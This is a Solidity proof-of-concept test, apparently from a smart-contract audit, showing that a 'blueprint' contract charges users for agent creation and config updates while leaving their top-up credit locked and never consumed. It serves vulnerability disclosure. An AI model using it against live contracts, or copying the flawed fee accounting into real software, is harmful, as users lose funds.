// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "./MockERC20.sol";

contract Exploit_511_L00_r1 is ExhibitHarness {
    address internal alice = address(0xA11CE1);
    uint256 internal constant AMOUNT = 100e18;

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), AMOUNT);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), AMOUNT);
        mockToken.mint(alice, 500e18);
        vm.prank(alice);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function exploit() internal override {
        _victim(alice);
        _attacker(alice);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);

        _setup();

        // Alice tops up her balance; tokens leave her wallet and credit userTopUpMp.
        vm.prank(alice);
        blueprint.userTopUp(address(mockToken), AMOUNT);
        assertEq(blueprint.userTopUpMp(alice, address(mockToken)), AMOUNT, "topup not credited");

        // Alice creates an agent with the same token: charged again, credit untouched.
        vm.prank(alice);
        bytes32 reqId = blueprint.createAgentWithToken(
            projectId, "proposal", address(0), "https://x", address(mockToken)
        );
        assertEq(blueprint.userTopUpMp(alice, address(mockToken)), AMOUNT, "topup consumed by createAgent");

        // Worker picks up the request, then Alice updates config: charged a third time.
        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(projectId, reqId);
        vm.prank(alice);
        blueprint.updateWorkerDeploymentConfig(address(mockToken), projectId, reqId, "newconfig");
        assertEq(blueprint.userTopUpMp(alice, address(mockToken)), AMOUNT, "topup consumed by update");

        // The credited balance was never usable: Alice paid 3x and still has locked credit.
        assertEq(mockToken.balanceOf(alice), 500e18 - 3 * AMOUNT, "alice balance");
        assertEq(mockToken.balanceOf(blueprint.feeCollectionWalletAddress()), 3 * AMOUNT, "fee wallet");
        assertEq(blueprint.userTopUpMp(alice, address(mockToken)), AMOUNT, "locked credit");
    }
}
